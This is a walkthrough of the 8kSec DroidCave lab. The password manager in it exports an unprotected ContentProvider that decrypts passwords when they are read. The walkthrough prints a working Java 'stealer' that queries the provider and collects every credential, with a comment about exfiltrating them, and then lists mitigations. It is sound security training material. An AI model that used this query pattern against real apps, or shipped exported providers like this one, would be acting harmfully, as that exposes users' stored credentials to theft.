---
title: "DroidCave — 8kSec (Secure Password Management)"
published: 2026-08-03
description: "A full walkthrough of the 8kSec DroidCave challenge: a password manager that exposes its vault through an exported Content Provider with no permission, so any installed app can read — and decrypt — every stored credential without a single runtime grant."
image: "/img/certs/8ksec/droidcave.jpg"
tags: [android, 8ksec, mobile-hacking-lab, content-provider, exported-components, keystore, idor, reverse-engineering]
category: "mobile"
draft: false
---

## The challenge

DroidCave is a password manager — *Secure Password Management*, as the title puts it. It keeps your credentials in a local database and offers to encrypt them with AES-256-GCM backed by the Android Keystore. The target package is `com.eightksec.droidcave`, and our job is to build a second app — `com.exploit.droidstealer` — that reads **the entire vault, including the encrypted entries, with a single tap and no runtime permission**.

The lesson the challenge is teaching is an old one that still ships constantly: a `ContentProvider` is a cross-app API, and if you export it without a permission, you have published your database to every app on the phone.

Tools: **jadx-gui** for the static review, **Android Studio** to build the attacker app, and **adb**.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui** and look at *Resources → AndroidManifest.xml*. The provider is the whole story:

```xml
<provider
    android:name="com.eightksec.droidcave.provider.PasswordContentProvider"
    android:authorities="com.eightksec.droidcave.provider"
    android:exported="true"
    android:grantUriPermissions="true"/>
```

Line by line, this is as open as a provider gets:

- **`exported="true"`** — any app can call into it.
- **No `android:readPermission`** — nothing gates reads.
- **No `android:writePermission`** — nothing gates writes either.
- **A fixed, predictable `authorities`** — we know the exact URI with no guessing.

The app also sets `allowBackup="true"` and targets a modern `minSdk=24` / `targetSdk=35`, so every current platform protection is on — and none of it helps, because the hole is in the app's own surface.

## The vault schema

Following `PasswordContentProvider` and the domain model in jadx-gui, the `passwords` table is straightforward:

| Column | Type | Notes |
|---|---|---|
| `id` | Long (PK) | auto-increment |
| `name` | String | entry title |
| `username` | String | login username |
| `password` | BLOB | plaintext or encrypted bytes |
| `url`, `notes` | String? | optional |
| `type` | String | category |
| `isFavorite` | Boolean | |
| `createdAt`, `updatedAt` | Long | timestamps |
| `isEncrypted` | Int (0/1) | encryption flag |

So some rows are stored as plaintext and some as AES-256-GCM ciphertext, with `isEncrypted` telling them apart.

## The part that turns bad into terminal

A permission-less provider over a password table is already game over for the plaintext rows. The detail that makes the *encrypted* rows fall too is **where the decryption happens**: the provider's query path decrypts on read, using the Keystore key that belongs to **DroidCave** — not to the caller. In other words, when a third-party app queries the provider, DroidCave helpfully hands back the decrypted password. The attacker never touches the key; the victim's own app does the decryption for them.

## Building the stealer

In **Android Studio** we build `com.exploit.droidstealer` with **no permissions** and a single button. Behind that button is one query:

```java
// com.exploit.droidstealer — one tap, whole vault
Uri uri = Uri.parse("content://com.eightksec.droidcave.provider/passwords");
Cursor c = getContentResolver().query(uri, null, null, null, null);
StringBuilder loot = new StringBuilder();
while (c != null && c.moveToNext()) {
    String name = c.getString(c.getColumnIndex("name"));
    String user = c.getString(c.getColumnIndex("username"));
    String pass = c.getString(c.getColumnIndex("password")); // already decrypted by the provider
    String url  = c.getString(c.getColumnIndex("url"));
    loot.append(name).append(" | ").append(user)
        .append(" | ").append(pass).append(" | ").append(url).append('\n');
}
// display or exfiltrate `loot`
```

## Running it

Install DroidCave, add a few entries (some encrypted), then install and open the stealer and press the button:

```bash
adb install -r DroidCave.apk
adb install -r droidstealer.apk
```

Every row comes back — titles, usernames, URLs, and the passwords in cleartext, including the ones marked `isEncrypted`. No permission prompt ever appears, because the attacker app asked for nothing.

## Mitigations

- **A password vault should not export a provider at all.** Set `exported="false"`; the app does not need other apps reaching its credentials.
- **If a provider must be shared, enforce `signature`-level read/write permissions**, so only apps signed with the same key can call it.
- **Never decrypt on behalf of an unauthenticated caller.** Decryption should require the user's presence (Keystore `setUserAuthenticationRequired`), so a silent query cannot produce plaintext.
- **Drop `allowBackup`** for an app holding secrets, and avoid fixed, guessable authorities as the only thing standing between an attacker and the data.
